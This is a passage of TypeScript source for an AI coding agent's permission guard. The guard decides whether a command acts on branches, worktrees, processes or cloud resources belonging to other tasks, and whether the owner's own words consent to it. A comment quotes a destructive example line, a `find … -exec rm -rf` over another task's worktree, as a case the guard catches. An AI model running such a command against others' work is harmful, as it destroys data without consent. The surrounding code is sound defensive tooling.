        for (const operand of unit.runtime ?? []) {
          for (const entry of others) {
            // Files by their globs (above); a worktree by what lists it (`git worktree list | awk …`), as a named entity,
            // unless the unit has globs (a listing's roots, its own patterns: round 6 narrowing): then by those, as a file.
            if (entry.kind === "path" || (entry.kind === "worktree" && unit.globs?.length) || !operand.kinds.includes(entry.kind)) continue;
            if (this.created.ledger.covers({ kind: entry.kind, name: entry.name })) continue;
            // A value the reader lost (`blind`: no producer hands it anything) is never this chat's own working tree
            // (an orchestrating chat may have made it: this chat works in it), and only evidence for the judge elsewhere.
            if (operand.blind && (entry.kind === "worktree" || entry.kind === "path") && this.inOwnTrees(entry.name)) continue;
            const also = this.entityForms(entry);
            if (operand.tests.every((test) => passes(test, entry.kind, entry.name, also))) note(entry, `, which \`${operand.by}\` could be handed`, entry.name, operand.blind === true);
          }
        }
        for (const glob of unit.globs ?? []) {
          for (const entry of others) {
            if (entry.kind !== "path" && entry.kind !== "worktree") continue;
            if (this.created.ledger.covers({ kind: entry.kind, name: entry.name })) continue;
            if (globsIntersect(glob, entry.name) || globsIntersect(`${glob.replace(/\/+$/, "")}/**`, entry.name)) note(entry, `, which ${glob} matches`, entry.name);
            // What the glob matches inside another task's working tree (`find .. -name node_modules -exec rm -rf {} +` over its
            // worktree): part of its work in progress (iteration 2). A folder it made keeps the narrower reading (its own names).
            else if (entry.kind === "worktree" && globsIntersect(glob, `${entry.name.replace(/\/+$/, "")}/**`)) note(entry, `: ${glob} matches inside it`, entry.name);
          }
        }
      }
      return out;
    };
    let hits = found();
    if (hits.length && this.ownerWordsNow) {
      await this.refreshOwnerWords();
      hits = found();
    }
    if (!hits.length) return undefined;
    const floored = hits.filter((item) => !item.review);
    const words = (items: typeof hits) => items.map((item) => `${item.what} (${item.why})`).join("; ");
    return floored.length ? { floor: words(floored) } : { review: words(hits) };
  }

  /**
   * Whether `path` lies inside this chat's own working tree (its cwd's git worktree, or the cwd without git;
   * `baseRoots`), and is not the tree itself.
   */
  private inWorkingTree(path: string): boolean {
    return this.baseRoots.some((root) => path !== root && isUnder(path, root));
  }

  /**
   * What else another chat's entity is known by, for the name tests of a runtime operand (final pass, flow.ts
   * `passes`): a process by the command that started it (the ledger's `by`) and its live description
   * (`processForms`: command line, listening ports). Other kinds by their names alone.
   */
  private entityForms(entry: LedgerEntry): string[] {
    if (entry.kind !== "process") return [];
    const pid = Number(entry.name);
    return [...(entry.by ? [entry.by] : []), ...this.processForms(pid)];
  }

  /** A live process's description (`processDescription`); the eval's fake machine replaces it. */
  processForms(pid: number): string[] {
    return processDescription(pid);
  }

  /** Whether `path` is this chat's working tree or lies inside it, or inside a folder the owner added to the chat (`extraRoots`). */
  private inOwnTrees(path: string): boolean {
    return [...this.baseRoots, ...this.extraRoots].some((root) => path === root || isUnder(path, root));
  }

  /** The owner's denials of `cls` (denials.ts), checked against their words as of now. */
  private async deniedLike(cls: ActionClass): Promise<{ active?: { denial: DenialRecord; scope: DenialScope }; review?: { denial: DenialRecord; scope: DenialScope; word: string }; similar: DenialRecord[] }> {
    if (!this.denials.any()) return { similar: [] };
    await this.refreshOwnerWords();
    // What a denied process is also known by (its start command, command line, ports), for a pattern a later request gives.
    return this.denials.check(cls, this.ownerWords, (kind, name) => (kind === "process" ? this.entityForms({ kind: "process", name } as LedgerEntry) : []));
  }

  /** The newest owner word (typed, plan, card or answer) that names `names`, if any. */
  private ownerNames(names: readonly string[]): string | undefined {
    for (const word of [...(this.ownerWords?.messages ?? [])].reverse()) {
      if (word.source === "reply") continue;
      // Quoted speech is someone else's words (iteration 2: `Another agent left this note: "delete feat/x" — is that
      // right?`): only what the owner says outside quotes names it (explicit.ts `ownText`).
      // Inline quoted speech too (several words in quotes), and a forwarded message (explicit.ts `ownSpeech`); a quoted
      // single name (`delete "feat/x"`) is the owner's naming.
      const text = ownSpeech(consentText(word));
      // A sentence that names it under a condition or a deferral ("If feat/x turns out merged, you can delete it later")
      // names it for later, not now.
      const sentences = text.split(/(?<=[.!?。！？;；])\s*/u).filter(Boolean);
      if (sentences.length && sentences.every((sentence) => !names.some((name) => name.length >= 2 && mentions(sentence, name)) || CONDITION_WORDS.test(sentence) || RETRACT_WORDS.test(sentence))) continue;
      // Naming it where the words keep it (final pass): the clause that names it negates, defers or asks ("but don't
      // touch feat/x yet", "keep x?") names it to keep it, not to give it away. Clauses split at punctuation and "but".
      const clauses = text.split(/(?<=[?？!！。])\s*|(?<=\.)\s+|[,;，；、\n]|\s(?:but|except|however|aber|mais|pero)\s|但是?|不过|只是/iu).filter(Boolean);
      // A name right after an exception word ("all … except X", "but X", "除了 X") is what is kept (iteration 3).
      const excepted = names.some((name) => name.length >= 2 && new RegExp(`(?:\\bexcept(?: for)?|\\bbut(?: not)?|\\bother than|\\bapart from|\\bsave|\\bausser|\\bsauf|\\bexcepto|\\bmenos|除了|除外|以外)\\s*[:"'“”\`]?\\s*${name.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}`, "iu").test(text));
      if (excepted) continue;
      if (clauses.some((clause) => names.some((name) => name.length >= 2 && mentions(clause, name)) && !(QUESTION.test(clause) || NEGATION_WORDS.test(clause) || RETRACT_WORDS.test(clause) || KEEP_WORDS.test(clause)))) return word.text;
      if (names.some((name) => name.length >= 2 && mentions(text, name)) && !clauses.some((clause) => names.some((name) => name.length >= 2 && mentions(clause, name)))) {
        if (!(QUESTION.test(text) || NEGATION_WORDS.test(text) || RETRACT_WORDS.test(text))) return word.text;
      }
    }
    return undefined;
  }

  /** Other chats' ledgers (`<agentDir>/cypher-permissions/ledger/*.jsonl`, not this chat's): what they made. Read once per minute at most. */
  private othersMade(): readonly LedgerEntry[] {
    const now = Date.now();
    if (this.othersCache && now - this.othersCache.at < 60_000) return this.othersCache.entries;
    const entries: LedgerEntry[] = [];
    const own = ledgerFile(this.agentDir, this.chatId);
    const dir = join(this.agentDir, "cypher-permissions", "ledger");
    try {
      const files = readdirSync(dir).filter((name) => name.endsWith(".jsonl") && join(dir, name) !== own);
      for (const name of files.slice(0, 200)) {
        const text = readFileSync(join(dir, name), "utf8");
        for (const line of text.split("\n").slice(-2000)) {
          if (!line.trim()) continue;
          try {
            const entry = JSON.parse(line) as LedgerEntry;
            const kind = entry && typeof entry.kind === "string" ? ledgerKind(entry.kind) : undefined;
            // One task's chats (a workspace and its threads, a plan's sessions) are no other task (round 6, W3).
            // A place that is gone (a removed worktree, a deleted file) is nobody's work (fixes 2026-12, item 4).
            if (kind && typeof entry.name === "string" && (entry.action ?? "create") !== "merge" && taskRelation(this.taskId, entry.task) !== "same" && !entryGone({ kind, name: entry.name })) entries.push({ ...entry, kind, chatId: entry.chatId ?? name.replace(/\.jsonl$/, "") });
          } catch {
            // A torn line: skipped.
          }
        }
      }
    } catch {
      // No other chat has a ledger.
    }
    this.othersCache = { at: now, entries };
    return entries;
  }
  private othersCache: { at: number; entries: LedgerEntry[] } | undefined;

  /**
   * What a line acts on that is not this task's (round 4, design §7.3.11): an entity another chat's
   * ledger says it made or started, or a branch that heads an open pull request this chat didn't open
   * (another task's work in review), and that this chat's own ledger and workspace don't hold. Each
   * with the owner's words that name it, if any. Generic over entity kinds: the ledger's matching
   * (ledger.ts `entryCovers`) decides what "the same" is.
   */
  private notThisTask(targets: readonly Target[]): { what: string; why: string; named?: string }[] {
    if (!targets.length) return [];
    const own = this.ownEntities();
    const out: { what: string; why: string; named?: string }[] = [];
    const others = this.othersMade();
    for (const target of targets) {
      const entity: LedgerEntity =
        target.kind === "branch"
          ? { kind: "branch", name: target.value, ...(target.remote ? { remote: target.remote } : {}) }
          : { kind: target.kind as LedgerEntity["kind"], name: target.kind === "path" || target.kind === "worktree" ? (this.classify(target.value, target.dir ?? this.cwd).path ?? target.value) : target.value };
      if (this.created.ledger.covers(entity) || (target.kind === "branch" && own.branches.includes(target.value))) continue;
      const bare = { ...entity, remote: undefined, repo: undefined };
      let why: string | undefined;
      const made = others.find((entry) => entryCovers({ ...entry, repo: undefined, remote: undefined }, bare));
      if (made) why = `another chat (${made.chatId ?? "unknown"}) ${made.action === "start" ? "started" : "made"} it`;
      if (!why && target.kind === "branch" && target.value !== UNKNOWN) {
        const open = this.pullRequestsWithHead(target.dir ?? this.cwd, target.value).find((pr) => pr.state === "open" && !own.prs.some((mine) => mine.number === pr.number));
        if (open) why = `it heads pull request #${open.number}, which is open and this chat didn't open`;
      }
      if (!why) continue;
      const named = this.ownerNames([target.value, basename(target.value)]);
      out.push({ what: `${target.kind} ${target.value}`, why, ...(named ? { named } : {}) });
    }
    return out;
  }

  /**
   * The entities of a cluster or cloud kind (`OTHER_TASK_FLOOR` since 6, no place) a line deletes or stops
   * (`DESTROYING_ACTIONS`) that this chat's ledger doesn't hold and no other chat's ledger names (`notThisTask` found
   * none): their origin is unknown to the code (another task's, made before ledgers,
   * or by hand). Files are left out (whether a file is the task's is the working tree's question), and processes (their
   * facts tell whose they are).
   */
  private originUnknown(targets: readonly Target[], known: readonly string[], line?: LineAssessment): string[] {
    const out: string[] = [];
    // The kinds the line's schema types its targets as (schema.ts): a namespace, not the generic resource.
    const typed = new Map<string, string>();
    for (const item of line?.commands ?? []) for (const target of typedTargets(unwrapped(item.words))?.targets ?? []) typed.set(target.name, target.kind);
    for (const target of targets) {
      // Processes are told by their facts (whose marker, which program), not by a ledger.
      if (!DESTROYING_ACTIONS.test(target.action) || target.kind === "path" || target.kind === "worktree" || target.kind === "process" || target.value === UNKNOWN) continue;
      const kind = ledgerKind(typed.get(target.value) ?? target.entity?.kind ?? target.kind) ?? (target.kind as LedgerEntity["kind"]);
      // Only the kinds the floor first held in round 6 that have no place (ledger.ts OTHER_TASK_FLOOR: a cluster's
      // namespace, context, cluster, a bucket, a cloud project): made by cluster and cloud tools whose making is often
      // in no chat's ledger here, and with no provenance line in the prompt before. Branches, pull requests, simulators,
      // containers keep the evidence they had (the grade, "What this task did itself").
      const row = OTHER_TASK_FLOOR[kind];
      if (!row || row.since !== 6 || row.located) continue;
      const what = `${kind} ${target.value}`;
      if (known.includes(what) || known.includes(`${target.kind} ${target.value}`) || out.includes(what)) continue;
      // `resource` is the kind of what no table types more narrowly: it may be this chat's entry of any kind by that name.
      if (this.created.ledger.covers({ kind, name: target.value }) || this.created.ledger.all().some((entry) => entry.name === target.value && (entry.kind === kind || entry.kind === "resource" || kind === "resource"))) continue;
      out.push(what);
    }
    return out;
  }

  /** The floor's `other-task` detail: what the line acts on that is another task's and the owner's words don't name. */
  private async foreignTargets(targets: readonly Target[]): Promise<string | undefined> {
    const unnamed = this.notThisTask(targets).filter((item) => !item.named);
    if (!unnamed.length) return undefined;
    if (this.ownerWordsNow) {
      await this.refreshOwnerWords();
      const still = this.notThisTask(targets).filter((item) => !item.named);
      if (!still.length) return undefined;
      return still.map((item) => `${item.what} (${item.why})`).join("; ");
    }
    return unnamed.map((item) => `${item.what} (${item.why})`).join("; ");
  }

  /** The explicit check's facts, each machine fact asked once (a scan checks every owner word against them). */
  private memoFacts(): ExplicitFacts {
    const facts = this.explicitFacts();
    const memo = <A extends unknown[], R>(fn: (...args: A) => R) => {
      const seen = new Map<string, R>();
      return (...args: A): R => {
        const key = JSON.stringify(args);
        if (!seen.has(key)) seen.set(key, fn(...args));
        return seen.get(key)!;
      };
    };
    return {
      originRepo: memo(facts.originRepo),
      release: memo(facts.release),
      ...(facts.pullRequestsWithHead ? { pullRequestsWithHead: memo(facts.pullRequestsWithHead) } : {}),
      ...(facts.worktreeBranch ? { worktreeBranch: memo(facts.worktreeBranch) } : {}),
      ...(facts.own ? { own: memo(facts.own) } : {}),
      ...(facts.currentBranch ? { currentBranch: memo(facts.currentBranch) } : {}),
    };
  }

  /** What a dangerous line's commands act on (explicit.ts), or why that is known only when it runs. */
  lineTargets(line: LineAssessment): LineTargets {
    const facts = this.riskFacts();
    const commands = line.commands.map((item, index) => {
      const danger = line.assessments![index].tier === "danger";
      // A dangerous redirection's file is a target of its own; the command's words, only when they are dangerous too.
      const fromWrites = danger && redirectRisk(item, facts)?.tier === "danger";
      const wordsDanger = danger && (!fromWrites || (!item.inert && assessCommand({ ...item, writes: [] }, facts).tier === "danger"));
      const writes = fromWrites ? item.writes.map((path) => (path === UNKNOWN ? UNKNOWN : (this.classify(path, item.cwd ?? this.cwd).path ?? path))) : [];
      return { words: this.shortRefspecs(item.words, item.cwd), cwd: item.cwd, danger: wordsDanger, ...(writes.length ? { writes } : {}) };
    });
    const read = lineTargets(commands, this.targetFacts());
    if (!("unknown" in read)) return read;
    // A destroyer whose owner Cypher can't tell still names what it destroys: the catalogue's rows, or the
    // generic destroy verb's operands, read as entities for the owner's words to name (explicit.ts `uncovered`).
    const own: Target[] = [];
    const named = commands.map((command) => {
      if (!command.danger || basename(command.words[0] ?? "") === "git") return command;
      const alone = lineTargets([command], this.targetFacts());
      if (!("unknown" in alone)) return command;
      const found = this.destroyedEntities(command.words, command.cwd);
      if (!found) return command;
      own.push(...found);
      return { ...command, danger: false };
    });
    if (own.length === 0) return { ...read, actions: this.unreadActions(line) };
    // The attributes are the line's (its dangerous commands' flags), whichever commands are read as entities.
    const again = { ...lineTargets(named, this.targetFacts()), ...(read.attributes ? { attributes: read.attributes } : {}) };
    return "unknown" in again ? { ...again, known: [...(again.known ?? []), ...own], actions: this.unreadActions(line) } : { ...again, targets: [...again.targets, ...own], ...(read.attributes ? { attributes: read.attributes } : {}) };
  }

  /** What a destroyer the target reader has no row for destroys, as entities: undefined when a name is known only when it runs. */
  private destroyedEntities(words: readonly string[], cwd: string | undefined): Target[] | undefined {
    if (words.includes(UNKNOWN)) return undefined;
    const destruction = targetsOf({ words, cwd, writes: [] }, this.catalogueFacts());
    if (destruction) {
      if (destruction.unknown || destruction.targets.length === 0) return undefined;
      const action = destruction.op === "stop" ? "stop" : "delete";
      return destruction.targets.map(([entity]) => ({ kind: entity.kind as Target["kind"], value: entity.name, action, entity: { ...entity } as Target["entity"], ...(cwd ? { dir: cwd } : {}) }));
    }
    const generic = genericDestroyer(words);
    if (!generic || generic.operands.length === 0 || generic.operands.includes(UNKNOWN)) return undefined;
    const action = /^(kill|stop|terminate)$/i.test(generic.verb) ? "stop" : "delete";
    const type = basename(words[0]);
    return generic.operands.map((name) => ({ kind: "resource" as Target["kind"], value: name, action, entity: { kind: "resource", name, type } as Target["entity"], ...(cwd ? { dir: cwd } : {}) }));
  }

  /** The action classes the line's unreadable dangers could be, for a consent to say (explicit.ts): the danger keys' families. */
  private unreadActions(line: LineAssessment): string[] {
    const actions = new Set<string>();
    for (const [index, item] of line.commands.entries()) {
      const assessment = line.assessments?.[index];
      if (assessment?.tier !== "danger") continue;
      const tool = readTool(item.words);
      if (tool && !("unknown" in tool)) actions.add(tool.action);
      const kind = `${assessment.kind ?? ""} ${assessment.key ?? ""}`;
      for (const [action, pattern] of UNREAD_ACTIONS) if (pattern.test(kind)) actions.add(action);
    }
    if (line.parsed.kind === "opaque" && /\b(push|publish|release|tag)\b/.test(line.kind ?? "")) actions.add("push");
    return [...actions];
  }

  /** A `git push`'s refspecs in their short spelling (risk.ts `normalRefspec`), so every spelling names the same target. */
  private shortRefspecs(words: readonly string[], cwd: string | undefined): readonly string[] {
    if (basename(words[0] ?? "") !== "git") return words;
    const at = words.indexOf("push");
    if (at < 0) return words;
    let remote = false;
    const current = cwd === undefined ? undefined : this.gitAt(cwd)?.current;
    return words.map((word, index) => {
      if (index <= at || word === UNKNOWN || word.startsWith("-")) return word;
      if (!remote) {
        remote = true;
        return word;
      }
      const forced = word.startsWith("+");
      const short = normalRefspec(forced ? word.slice(1) : word, current);
      return forced ? `+${short}` : short;
    });
  }

  private targetFacts(): TargetFacts {
    return {
      git: (dir) => this.gitAt(dir),
      tagExists: (dir, name) => this.tagExists(dir, name),
      readFile: (path) => {
        try {
          return readFileSync(path, "utf8");
        } catch {
          return undefined;
        }
      },
    };
  }

  private explicitFacts(): ExplicitFacts {
    return {
      originRepo: (dir) => this.originRepo(dir),
      release: (dir, commit, version) => this.releaseFacts(dir, commit, version),
      pullRequestsWithHead: (dir, branch) => this.pullRequestsWithHead(dir, branch),
      worktreeBranch: (path) => this.catalogueFacts().worktreeBranch?.(path),
      currentBranch: (dir) => this.gitAt(dir)?.current,
      own: () => this.ownEntities(),
    };
  }

  /**
   * This task's own branches and pull requests, by code-checked facts: the
   * branch checked out in each of the chat's project folders (not a default
   * one), the branches the ledger says it made, the heads of pull requests
   * it opened; the pull requests it opened, and those gh lists with its one
   * branch as their head. A consent that names an action and no target binds
   * to the one of these that fits (explicit.ts `ownTarget`).
   */
  private ownEntities(): { branches: string[]; prs: PullRequestFact[] } {
    const entries = this.created.ledger.all();
    const prs: PullRequestFact[] = entries
      .filter((entry) => entry.kind === "pr" && (entry.action ?? "create") === "create")
      .map((entry) => ({ number: entry.name, ...(entry.head ? { head: entry.head } : {}), ...(entry.repo && !entry.repo.startsWith("/") ? { repo: entry.repo.toLowerCase() } : {}) }));
    const branches = new Set<string>([
      ...this.workspaceBranches(),
      ...entries.filter((entry) => entry.kind === "branch" && entry.remote === undefined && (entry.action ?? "create") === "create").map((entry) => entry.name),
      ...prs.flatMap((pr) => (pr.head ? [pr.head] : [])),
    ]);
    if (branches.size === 1) for (const pr of this.pullRequestsWithHead(this.cwd, [...branches][0])) if (!prs.some((known) => known.number === pr.number)) prs.push(pr);
    return { branches: [...branches], prs };
  }

  /** Pull requests by head branch, as gh last said (per directory and branch). */
  private readonly prsByHead = new Map<string, PullRequestFact[]>();

  /** The pull requests whose head is `branch`: the ledger's, and gh's for the repository at `dir`. */
  private pullRequestsWithHead(dir: string | undefined, branch: string): PullRequestFact[] {
    const own = this.created.ledger
      .all()
      .filter((entry) => entry.kind === "pr" && entry.head === branch)
      .map((entry): PullRequestFact => ({ number: entry.name, head: branch, ...(entry.repo ? { repo: entry.repo.toLowerCase() } : {}) }));
    // gh only where origin is a hosted repository it can ask.
    if (branch === UNKNOWN || branch.startsWith("-") || this.originRepo(dir ?? this.cwd) === undefined) return own;
    const key = `${dir ?? this.cwd}\0${branch}`;
    if (!this.prsByHead.has(key)) {
      const result = spawnSync("gh", ["pr", "list", "--head", branch, "--state", "all", "--limit", "5", "--json", "number,headRefName,baseRefName,state"], {
        cwd: dir ?? this.cwd,
        encoding: "utf8",
        stdio: ["ignore", "pipe", "ignore"],
        timeout: 8000,
      });
      let listed: PullRequestFact[] = [];
      try {
        const parsed = result.status === 0 ? (JSON.parse(result.stdout) as { number?: unknown; headRefName?: unknown; baseRefName?: unknown; state?: unknown }[]) : [];
        listed = parsed
          .filter((item) => typeof item.number === "number" && item.headRefName === branch)
          .map((item) => ({ number: String(item.number), head: branch, ...(typeof item.baseRefName === "string" ? { base: item.baseRefName } : {}), ...(typeof item.state === "string" ? { state: item.state.toLowerCase() } : {}) }));
      } catch {
        listed = [];
      }
      this.prsByHead.set(key, listed);
    }
    return [...own, ...(this.prsByHead.get(key) ?? [])];
  }

  /** A tag of that name exists in the repository at `dir`. */
  tagExists(dir: string, name: string): boolean {
    if (name === UNKNOWN || name.startsWith("-")) return false;
    const key = `${dir}\0${name}`;
    if (this.gitCache?.tags.has(key)) return this.gitCache.tags.get(key)!;
    const exists = spawnSync("git", ["-C", dir, "rev-parse", "-q", "--verify", `refs/tags/${name}`], { stdio: "ignore", timeout: 3000 }).status === 0;
    this.gitCache?.tags.set(key, exists);
    return exists;
  }

  /** The `owner/name` of the repository `origin` points at in `dir`. */
  originRepo(dir: string): string | undefined {
    const result = spawnSync("git", ["-C", dir, "remote", "get-url", "origin"], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
    return result.status === 0 ? repoName(result.stdout.trim()) : undefined;
  }

  /**
   * Whether a release tag's commit is on the remote's default branch (as
   * last fetched), and holds the tag's version in its files: "release a
   * new version" then covers a tag of that version there and no other.
   */
  releaseFacts(dir: string, commit: string, version: string): { onDefault?: boolean; hasVersion?: boolean } {
    const git = (...args: string[]) => spawnSync("git", ["-C", dir, ...args], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 5000 });
    if (commit === UNKNOWN || commit.startsWith("-")) return {};
    const resolved = git("rev-parse", "-q", "--verify", `${commit}^{commit}`);
    if (resolved.status !== 0) return {};
    const sha = resolved.stdout.trim();
    let onDefault: boolean | undefined;
    for (const branch of this.gitAt(dir)?.defaults ?? []) {
      const ref = `refs/remotes/origin/${branch}`;
      if (git("rev-parse", "-q", "--verify", ref).status !== 0) continue;
      onDefault = git("merge-base", "--is-ancestor", sha, ref).status === 0;
      if (onDefault) break;
    }
    const grep = git("grep", "-q", "-F", "-w", "-e", version, sha, "--");
    return { onDefault, hasVersion: grep.status === 0 ? true : grep.status === 1 ? false : undefined };
  }

  /** A chat or task grant to run commands like these outside the sandbox. */
  private addCommandGrant(pattern: Offered, scope: "chat" | "task", by: "judge" | "user", label: string | undefined): void {
    const grant = newGrant({
      capability: "read",
      paths: [],
      pattern: pattern.match,
      label,
      sha256: pattern.sha256,
      ...(pattern.env.length ? { env: [...pattern.env] } : {}),
      scope,
      approvedBy: by,
      chatId: this.chatId,
      ...(scope === "task" ? { turn: this.grants.turn, dangers: [...pattern.dangers] } : {}),
    });
    this.grants.add(grant);
    if (scope === "chat") this.appendEntry?.(GRANT_ENTRY, grant);
  }

  // --- Migrating rules from before risk tiers ----------------------------------

  /**
   * Once per user file (`rulesVersion` 2): drop the command rules the risk
   * tiers make useless or too broad, after a backup. Inspections and
   * filters need no rule now; a dangerous one would no longer vouch (it
   * asks every task); a one-off command as written never matches again.
   * Returns what was removed and why, for one notice.
   */
  migrateRules(): { removed: { rule: string; why: string }[]; backup: string } | undefined {
    const root = readUserConfig(this.agentDir);
    if (!root || root.rulesVersion === 2) return undefined;
    const commands = Array.isArray(root.commands) ? (root.commands as CommandRule[]) : [];
    if (commands.length === 0) {
      editUserConfig(this.agentDir, (file) => {
        file.rulesVersion = 2;
      });
      this.configStamp = this.readStamp();
      return undefined;
    }
    const removed: { rule: string; why: string }[] = [];
    const facts = this.riskFacts();
    const kept = commands.filter((rule) => {
      const why = rule.decision === "allow" && Array.isArray(rule.match) && rule.acknowledgeDanger !== true ? this.ruleFate(rule, facts) : undefined;
      if (why) removed.push({ rule: describePattern(rule.match), why });
      return !why;
    });
    const stamp = new Date().toISOString().slice(0, 10);
    const backup = join(this.agentDir, `${CONFIG_FILE}.bak-${stamp}`);
    try {
      writeFileSync(backup, `${JSON.stringify(root, null, 2)}\n`, { mode: 0o600 });
    } catch {
      return undefined;
    }
    editUserConfig(this.agentDir, (file) => {
      file.commands = kept;
      file.rulesVersion = 2;
    });
    this.config.commands = this.config.commands.filter((rule) => !removed.some((item) => item.rule === describePattern(rule.match)));
    this.configStamp = this.readStamp();
    return { removed, backup };
  }

  private ruleFate(rule: CommandRule, facts: RiskFacts): string | undefined {
    const literal = rule.match.filter((word) => word !== "**");
    const open = rule.match.includes("**");
    if (literal.some((word) => /[*?]/.test(word))) return undefined;
    if (!open && filterInputs(literal) !== undefined) return "a filter, which needs no rule";
    const worst = assessCommand({ words: open ? [...literal, UNKNOWN] : literal, cwd: this.cwd, reads: [], writes: [] }, facts);
    if (worst.tier === "danger") return `dangerous (${worst.kind}): it asks each task now`;
    const exact = assessCommand({ words: literal, cwd: this.cwd, reads: [], writes: [] }, facts);
    if (exact.tier === "inspect" && INSPECT.some((entry) => inspectMatches(entry, viewOf(literal)))) return "it only inspects, which runs without a rule now";
    if (!open && literal.slice(1).some((word) => word.startsWith("/"))) return "a one-off command as written";
    return undefined;
  }

  // --- Facts for the risk classifier -----------------------------------------

  private readonly gitFacts: Map<string, GitFacts | undefined>;
  private kubeCurrent: string | null | undefined;

  /** What risk.ts needs to know about this machine. */
  riskFacts(): RiskFacts {
    let places: string[] | undefined;
    return {
      classify: (path, cwd) => (cwd === undefined && !isAbsolute(path) && !path.startsWith("~") ? undefined : this.classify(path, cwd ?? this.cwd)),
      disposable: (path) => this.paths.inWorkspace(path) || this.paths.inScratch(path) || this.paths.isWritableSupport(path),
      protectedTargets: this.config.protectedTargets,
      inspect: this.config.inspect,
      ownsProcesses: (target) => this.ownsProcesses(target),
      processFacts: (target) => this.processFacts(target),
      created: {
        has: (path) => this.created.has(path),
        worktree: (path) => this.created.worktree(path),
        branch: (name) => this.created.branch(name),
        named: (name) => this.created.named(name),
        pullRequest: (number) => this.created.all().entities.some((entry) => entry.kind === "pr" && (entry.action ?? "create") === "create" && entry.name === number),
        destroys: (command) => {
          const found = this.created.destroys({ ...command, cwd: command.cwd }, this.catalogueFacts());
          return found ? { own: found.own, op: found.op, why: found.why, kinds: found.kinds } : undefined;
        },
      },
      permissionSystem: (path) => this.paths.isPermissionSystem(path) !== undefined,
      couldBe: (pattern, cwd, options) => this.couldBe(pattern, cwd, options),
      tainted: (path) => this.taintedPath(path),
      taintedRepo: (dir) => this.taintedRepo(dir),
      secretInside: (dir) => this.secretInside(dir),
      permissionPlaces: () => (places ??= this.permissionPlaces()),
      installedApp: (path) => this.installedApp(path),
      git: (dir) => this.gitAt(dir),
      inWorkspace: (dir) => this.paths.inWorkspace(this.paths.canonical(dir, this.cwd)),
      workspaceBranches: () => this.workspaceBranches(),
      kubeContext: (args) => this.kubeContext(args),
      programIsLocal: (words) => {
        const resolved = this.resolveIn(words[0] ?? "", this.cwd);
        return resolved !== undefined && this.writableRoots().some((root) => isUnder(resolved, root));
      },
      projectTool: (name, cwd) =>
        name !== UNKNOWN &&
        /^[@\w./-]+$/.test(name) &&
        this.toolDirs(cwd).some((root) => [join(root, "node_modules", ".bin", basename(name)), join(root, ".venv", "bin", basename(name))].some((path) => existsSync(path))),
    };
  }

  /**
   * Where a project tool may resolve from (`npx` walks up from where it runs): the chat's cwd and
   * project folders, and every directory from `cwd` up to the project folder holding it.
   */
  /**
   * What a word known only when it runs could be (round 5): every glob it stands for (resolve.ts
   * `resolvePattern`: braces, the environment, `~`, the directory, `..`, symlinks), classified by what it
   * matches now and by the patterns it could match (paths.ts `classifyPattern`).
   */
  couldBe(pattern: string, cwd: string | undefined, options: { subtree?: boolean } = {}): PatternFinding {
    const at = cwd === undefined ? undefined : this.paths.canonical(cwd, this.cwd);
    const resolved = resolvePattern(pattern, { home: this.home, cwd: at });
    const finding: PatternFinding & { matches: Classification[]; fixed: string[] } = { anywhere: resolved.anywhere, fixed: [], matches: [] };
    for (const glob of resolved.globs) {
      const fixed = globBase(glob.replace(/\\(.)/g, "$1"));
      if (!finding.fixed.includes(fixed)) finding.fixed.push(fixed);
      const found = this.paths.classifyPattern(glob, { ...options, unknownText: resolved.unknownText });
      finding.matches.push(...found.matches);
      finding.sensitive ??= found.sensitive;
      finding.permissionSystem ??= found.permissionSystem;
      if (found.guard === "self" || (found.guard && !finding.guard)) finding.guard = found.guard;
      const installed = [...found.matches.map((item) => item.path), ...(resolved.anywhere ? [] : [fixed])].find((path) => this.installedApp(path) && !installedProgram(path));
      finding.installed ??= installed;
    }
    return finding;
  }

  private toolDirs(cwd: string | undefined): string[] {
    const dirs = [this.cwd, ...this.roots];
    if (cwd === undefined) return dirs;
    let dir = this.paths.canonical(cwd, this.cwd);
    const root = this.roots.find((candidate) => isUnder(dir, candidate));
    if (root === undefined) return dirs;
    for (let depth = 0; depth < 32 && dir !== root && isUnder(dir, root); depth++) {
      dirs.push(dir);
      dir = dirname(dir);
    }
    return dirs;
  }

  private gitAt(dir: string): GitFacts | undefined {
    if (this.gitFacts.has(dir)) return this.gitFacts.get(dir);
    const git = (...args: string[]) => {
      const result = spawnSync("git", ["-C", dir, ...args], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
      return result.status === 0 ? result.stdout.trim() : undefined;
    };
    let facts: GitFacts | undefined;
    if (git("rev-parse", "--git-dir") !== undefined) {
      const remoteHead = git("rev-parse", "--abbrev-ref", "origin/HEAD");
      const defaults = [...new Set(["main", "master", ...(remoteHead ? [remoteHead.replace(/^origin\//, "")] : [])])];
      const branches = new Set((git("for-each-ref", "--format=%(refname:short)", "refs/heads") ?? "").split("\n").filter(Boolean));
      facts = { current: git("symbolic-ref", "--short", "-q", "HEAD"), defaults, isBranch: (name) => branches.has(name) };
    }
    this.gitFacts.set(dir, facts);
    return facts;
  }

  private kubeContext(args: readonly string[]): string | undefined {
    for (let i = 0; i < args.length; i++) {
      if (args[i] === "--context") return args[i + 1] === UNKNOWN ? undefined : args[i + 1];
      if (args[i].startsWith("--context=")) return args[i].slice("--context=".length);
    }
    if (this.kubeCurrent === undefined) {
      const result = spawnSync("kubectl", ["config", "current-context"], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
      this.kubeCurrent = result.status === 0 ? result.stdout.trim() : null;
    }
    return this.kubeCurrent ?? undefined;
  }

  /** The variable every command the agent runs carries, so its processes can be told from the user's. */
  get processMarker(): { name: string; value: string } | undefined {
    return this.chatId ? { name: PROCESS_MARKER, value: this.chatId } : undefined;
  }

  /**
   * Whether every process a `kill` would stop carries this chat's marker in
   * its environment (it started them, or they descend from its commands).
   * Undefined when that cannot be read.
   */
  ownsProcesses(target: KillTarget): boolean | undefined {
    const marker = this.processMarker;
    if (!marker) return undefined;
    let pids: number[];
    if ("pids" in target) pids = target.pids;
    else {
      const result = spawnSync("pgrep", target.pgrep, { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
      if (result.status !== 0 && result.status !== 1) return undefined;
      pids = result.stdout.split("\n").filter(Boolean).map(Number);
    }
    const want = `${marker.name}=${marker.value}`;
    let unreadable = false;
    for (const pid of pids) {
      // Gone: stopping it does nothing. Another user's: never this chat's.
      try {
        process.kill(pid, 0);
      } catch (error) {
